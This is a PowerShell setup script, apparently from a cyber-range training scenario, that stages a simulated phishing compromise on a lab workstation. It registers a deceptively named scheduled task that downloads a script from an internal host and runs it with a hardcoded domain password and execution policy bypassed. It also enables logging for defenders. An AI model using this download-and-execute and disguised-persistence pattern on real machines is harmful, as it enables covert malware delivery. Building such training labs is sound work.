$ErrorActionPreference = 'Continue'
# tier-8 "Phish Fry" - workstation 1 (10.0.10.15) plants.
# Shipped in the Windows user data (windows/ws1.ps1), run once at the end of
# setup as SYSTEM, then deleted by the template. Log: scenario-setup.log.
$log = 'C:\ProgramData\acmee\phish.log'
function L($m) { "$(Get-Date -Format s) $m" | Add-Content $log }

# Script Block Logging on: the phish run leaves a trail Blue can read.
$sbl = 'HKLM:\SOFTWARE\Microsoft\Windows\PowerShell\ScriptBlockLogging'
New-Item -Path $sbl -Force | Out-Null
Set-ItemProperty -Path $sbl -Name EnableScriptBlockLogging -Value 1 -Type DWord
L 'script block logging enabled'

# Stamp-gated one-shot: at build+30 min the "employee activity" habit turns
# into opening the settlement mail attachment, run as the domain user aturing.
$dir = 'C:\ProgramData\acmee'
$run = @'
$dir = 'C:\ProgramData\acmee'
if (Test-Path "$dir\.phish-fired") { exit 0 }
$stamp = [int](Get-Content "$dir\.phish-fireat" -ErrorAction SilentlyContinue)
if ([int][double]::Parse((Get-Date -UFormat %s)) -lt $stamp) { exit 0 }
New-Item -ItemType File -Path "$dir\.phish-fired" -Force | Out-Null
try {
    Invoke-WebRequest -UseBasicParsing -TimeoutSec 30 'http://10.0.10.10/download?file=settlement.ps1' `
        -OutFile 'C:\Users\Public\settlement.ps1'
    $pw = ConvertTo-SecureString 'Ranger!86' -AsPlainText -Force
    $cred = New-Object Management.Automation.PSCredential('aturing@cybersecurity.club', $pw)
    Start-Process powershell -Credential $cred -ArgumentList '-NoProfile','-ExecutionPolicy','Bypass','-File','C:\Users\Public\settlement.ps1'
    "$(Get-Date -Format s) settlement ran as aturing" | Add-Content 'C:\ProgramData\acmee\phish.log'
} catch { "$(Get-Date -Format s) FAIL $_" | Add-Content 'C:\ProgramData\acmee\phish.log' }
'@
Set-Content "$dir\phish-run.ps1" $run
$fireAt = [int][double]::Parse((Get-Date -UFormat %s)) + 1800   # build + 30 min
Set-Content "$dir\.phish-fireat" $fireAt
schtasks /create /tn 'ACMEE settlement reminder' /sc minute /mo 1 /ru SYSTEM /f `
    /tr "powershell -NoProfile -ExecutionPolicy Bypass -File $dir\phish-run.ps1" | Out-Null
L 'settlement task armed (fires at stamp, once, as aturing)'